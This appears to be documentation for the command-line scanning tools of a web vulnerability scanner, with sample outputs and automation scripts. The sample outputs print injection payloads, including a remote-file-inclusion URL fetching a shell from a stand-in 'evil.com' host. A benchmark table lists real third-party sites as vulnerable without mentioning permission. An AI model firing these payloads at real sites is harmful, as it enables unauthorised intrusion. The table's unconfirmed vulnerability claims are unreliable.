# Quick Scan Tools Documentation

## 🚀 Overview

WebVuln Scanner provides three command-line tools for rapid security testing:

1. **check.sh** - Ultra-fast security checks (30-60s)
2. **scan.sh** - Full-featured scanning with rich output (1-5min)  
3. **quick_scan.py** - Python-based automation tool (1-5min)

## 📋 Tool Comparison

| Feature | check.sh | scan.sh | quick_scan.py |
|---------|----------|---------|---------------|
| **Speed** | ⚡ 30-60s | 🚀 1-5min | 🐍 1-5min |
| **Output** | Simple | Rich/Colored | JSON Export |
| **Scan Types** | OWASP only | All types | All types |
| **Progress** | Dots | Spinner/Progress | Progress Bar |
| **Best For** | CI/CD, Quick checks | Manual testing | Automation |
| **Dependencies** | Bash, curl, jq | Bash, curl, jq | Python 3, requests |

## 🔧 Installation & Setup

### Prerequisites
```bash
# Required tools (usually pre-installed)
curl --version
jq --version

# For Python script (optional)
python3 --version
pip3 install requests
```

### Make Scripts Executable
```bash
chmod +x check.sh scan.sh quick_scan.py
```

### Verify Scanner is Running
```bash
# Check if WebVuln Scanner API is accessible
curl http://localhost:5000/api/scanner/list

# If not running, start with Docker
docker-compose up -d
```

## 🎯 Usage Guide

### 1. check.sh - Quick Security Check

**Syntax:**
```bash
./check.sh <URL>
```

**Examples:**
```bash
# Basic usage
./check.sh example.com
./check.sh https://api.mysite.com

# The script automatically adds https:// if missing
./check.sh github.com
```

**Sample Output:**
```
🔍 Quick security check for: https://github.com
Starting scan...
✅ Scan started (ID: abc123...)
.........✅ Scan completed!

📊 Security Score:
🟡 MEDIUM RISK - Some issues found
Total vulnerabilities: 2

Top vulnerabilities:
• Security Misconfiguration (MEDIUM)
• Security Misconfiguration (MEDIUM)

Full report: curl http://localhost:5000/api/scanner/results/abc123...
```

### 2. scan.sh - Full Featured Scanning

**Syntax:**
```bash
./scan.sh <URL> [scan_type]
```

**Scan Types:**
- `owasp` - OWASP Top 10 vulnerabilities (default, fastest)
- `custom` - Advanced exploit detection
- `comprehensive` - Both OWASP + custom (most thorough)

**Examples:**
```bash
# Basic OWASP scan (default)
./scan.sh https://example.com

# Custom exploit scan
./scan.sh https://api.site.com custom

# Comprehensive scan (recommended)
./scan.sh https://target.com comprehensive
```

**Sample Output:**
```
🔍 WebVuln Scanner - Quick Scan
═══════════════════════════════════
🎯 Target: https://example.com
🔧 Type: comprehensive
⏰ Started: 2025-11-25 16:28:08
═══════════════════════════════════
🚀 Starting scan...
✅ Scan initiated successfully
📋 Scan ID: cfc5803b-c736-423c-8a3d
🏃 Task ID: 32c86044-74d0-41c6

⠦ Scanning... | Status: completed | Time: 49s | Vulns: 3
🎉 Scan completed successfully!
═══════════════════════════════════
📊 VULNERABILITY SUMMARY:
   🔴 Critical: 1
   🟠 High:     2
   🟡 Medium:   0
   🟢 Low:      0
   📈 Total:    3
   ⏱️  Duration: 49s

🚨 VULNERABILITIES DETECTED:
═══════════════════════════════════
   1. Command Injection (CRITICAL)
      📍 https://example.com?cmd=; ls -la
      💬 OS command execution vulnerability
      🎯 Payload: ; ls -la

   2. Remote File Inclusion (HIGH)
      📍 https://example.com?file=http://evil.com/shell.txt
      💬 Remote file inclusion vulnerability
      🎯 Payload: http://evil.com/shell.txt

🛡️  RISK ASSESSMENT:
   🚨 IMMEDIATE ACTION REQUIRED - Critical vulnerabilities found!

📋 NEXT STEPS:
   1. Generate detailed report: curl -X POST http://localhost:5000/api/reports/generate/cfc5803b... -d '{"format": "html"}' > report.html
   2. View results: curl http://localhost:5000/api/scanner/results/cfc5803b... | jq
   3. Get summary: curl http://localhost:5000/api/reports/summary/cfc5803b...
═══════════════════════════════════
✅ Scan completed. Scan ID: cfc5803b-c736-423c-8a3d
```

### 3. quick_scan.py - Python Integration

**Syntax:**
```bash
python3 quick_scan.py <URL> [options]
```

**Options:**
```bash
--type {owasp,custom,comprehensive}    Scan type (default: owasp)
--timeout SECONDS                      Scan timeout (default: 300)
--api URL                             API base URL (default: http://localhost:5000)
--help                                Show help message
```

**Examples:**
```bash
# Basic scan
python3 quick_scan.py https://example.com

# Comprehensive scan with custom timeout
python3 quick_scan.py https://api.site.com --type comprehensive --timeout 600

# Custom API endpoint
python3 quick_scan.py https://target.com --api http://scanner.company.com:5000
```

**Sample Output:**
```
🔍 Starting COMPREHENSIVE scan on: https://example.com
⏰ Started at: 2025-11-25 09:15:49
────────────────────────────────────────────────────────────
✅ Scan initiated successfully
📋 Scan ID: cb2a1d5d-1917-4fe3-8863
🏃 Task ID: af5939e1-566e-4ef8-8fbb
────────────────────────────────────────────────────────────
🔄 Scanning... | Status: RUNNING | Time: 45s | Vulns: 2
────────────────────────────────────────────────────────────
🎯 SCAN COMPLETED SUCCESSFULLY
────────────────────────────────────────────────────────────

📊 VULNERABILITY SUMMARY:
   🔴 Critical: 0
   🟠 High:     2
   🟡 Medium:   0
   🟢 Low:      0
   📈 Total:    2
   ⏱️  Duration: 45s

🚨 VULNERABILITIES DETECTED:
────────────────────────────────────────────────────────────

🟠 HIGH SEVERITY (2 found):
   1. Remote File Inclusion
      📍 URL: https://example.com?file=http://evil.com/shell.txt
      💬 Description: Remote File Inclusion vulnerability detected
      🎯 Payload: http://evil.com/shell.txt

   2. Server-Side Template Injection
      📍 URL: https://example.com?template={{7*7}}
      💬 Description: SSTI vulnerability detected
      🎯 Payload: {{7*7}}

🛡️  RISK ASSESSMENT:
   ⚠️  HIGH RISK - Patch vulnerabilities soon

📋 NEXT STEPS:
   1. Review detailed HTML report
   2. Prioritize fixes by severity
   3. Implement security patches
   4. Re-scan after fixes
────────────────────────────────────────────────────────────

💾 Results saved to: scan_example.com_20251125_161549.json
```

## 🔄 Automation & Integration

### CI/CD Integration

**GitHub Actions:**
```yaml
name: Security Scan
on: [push, pull_request]

jobs:
  security-scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
      - name: Start Scanner
        run: docker-compose up -d
      - name: Wait for Scanner
        run: sleep 30
      - name: Security Check
        run: |
          ./check.sh ${{ env.DEPLOY_URL }}
          if [ $? -ne 0 ]; then
            echo "::error::Security vulnerabilities detected"
            exit 1
          fi
```

**Jenkins Pipeline:**
```groovy
pipeline {
    agent any
    stages {
        stage('Security Scan') {
            steps {
                script {
                    def result = sh(
                        script: "./check.sh ${env.DEPLOY_URL}",
                        returnStatus: true
                    )
                    if (result != 0) {
                        error("Security vulnerabilities found!")
                    }
                }
            }
        }
    }
}
```

### Batch Scanning
```bash
#!/bin/bash
# Scan multiple websites

URLS=(
    "https://site1.com"
    "https://api.site2.com" 
    "https://app.site3.com"
)

for url in "${URLS[@]}"; do
    echo "🔍 Scanning: $url"
    ./check.sh "$url"
    echo "────────────────────────────────"
done
```

### Slack Integration
```bash
#!/bin/bash
# Send security alerts to Slack

RESULT=$(./check.sh "$1" 2>&1)
EXIT_CODE=$?

if echo "$RESULT" | grep -q "CRITICAL\\|HIGH RISK"; then
    curl -X POST -H 'Content-type: application/json' \\
        --data "{\"text\":\"🚨 Security Alert for $1:\\n\`\`\`$RESULT\`\`\`\"}" \\
        "$SLACK_WEBHOOK_URL"
fi

exit $EXIT_CODE
```

### Monitoring Script
```bash
#!/bin/bash
# Monitor websites continuously

SITES=("site1.com" "site2.com" "site3.com")
INTERVAL=3600  # 1 hour

while true; do
    for site in "${SITES[@]}"; do
        echo "$(date): Checking $site"
        ./check.sh "$site" || echo "⚠️  Issues found on $site"
    done
    sleep $INTERVAL
done
```

## 📊 Performance Benchmarks

### Real-World Test Results

| Website | Tool | Scan Type | Time | Vulnerabilities | Status |
|---------|------|-----------|------|----------------|---------|
| httpbin.org | check.sh | OWASP | 49s | 1 XSS | 🟡 Medium |
| github.com | check.sh | OWASP | 9s | 2 Misconfig | 🟡 Medium |
| phutr1210.vercel.app | scan.sh | Comprehensive | 7s | 2 RFI | 🟠 High |
| developer.themoviedb.org | scan.sh | Comprehensive | 1m52s | 16 Mixed | 🔴 Critical |
| fptsoftware.com | scan.sh | Comprehensive | 42s | 8 RFI+SSTI | 🟠 High |

### Performance Tips

1. **Use check.sh for routine monitoring** - Fastest option for regular checks
2. **Use scan.sh comprehensive for thorough assessment** - Best balance of speed and coverage  
3. **Run scans during low-traffic periods** - Reduces impact on target systems
4. **Implement scan result caching** - Avoid repeated scans of same endpoints
5. **Use timeouts appropriately** - Prevent hanging scans on slow targets

## 🔧 Troubleshooting

### Common Issues

**1. Scanner API Not Responding**
```bash
# Check if containers are running
docker-compose ps

# Restart if needed
docker-compose restart web

# Check logs
docker-compose logs web
```

**2. Permission Denied**
```bash
# Make scripts executable
chmod +x check.sh scan.sh quick_scan.py

# Check file permissions
ls -la *.sh *.py
```

**3. Missing Dependencies**
```bash
# Install jq (for JSON parsing)
# macOS
brew install jq

# Ubuntu/Debian
sudo apt-get install jq

# CentOS/RHEL
sudo yum install jq
```

**4. Python Script Issues**
```bash
# Install requests module
pip3 install requests

# Or use virtual environment
python3 -m venv venv
source venv/bin/activate
pip install requests
```

**5. Scan Timeouts**
```bash
# Increase timeout for slow targets
./scan.sh https://slow-site.com comprehensive
# If it times out, try OWASP only
./check.sh https://slow-site.com
```

### Debug Mode

**Enable verbose curl output:**
```bash
# Edit scripts to add -v flag to curl commands
curl -v http://localhost:5000/api/scanner/start ...
```

**Check API responses manually:**
```bash
# Test API connectivity
curl -s http://localhost:5000/api/scanner/list | jq

# Start scan manually
curl -X POST http://localhost:5000/api/scanner/start \\
  -H "Content-Type: application/json" \\
  -d '{"target_url": "https://example.com", "scan_type": "owasp"}' | jq
```

## 📚 Advanced Usage

### Custom Scan Profiles
```bash
# Create custom scan function
quick_scan() {
    local url="$1"
    local type="${2:-owasp}"
    
    echo "🔍 Scanning $url with $type profile..."
    ./scan.sh "$url" "$type"
}

# Use it
quick_scan "example.com" "comprehensive"
```

### Report Generation
```bash
# Generate HTML report after scan
SCAN_ID=$(./scan.sh https://example.com comprehensive | grep "Scan ID:" | cut -d' ' -f3)
curl -X POST http://localhost:5000/api/reports/generate/$SCAN_ID \\
  -H "Content-Type: application/json" \\
  -d '{"format": "html"}' > report_$(date +%Y%m%d).html
```

### Integration with Other Tools
```bash
# Chain with nmap port scan
nmap_and_scan() {
    local target="$1"
    
    echo "🔍 Port scanning $target..."
    nmap -p 80,443,8080,8443 "$target"
    
    echo "🔒 Vulnerability scanning $target..."
    ./scan.sh "https://$target" comprehensive
}
```

---

**For more information, see the main [README.md](README.md) and [API documentation](API.md).**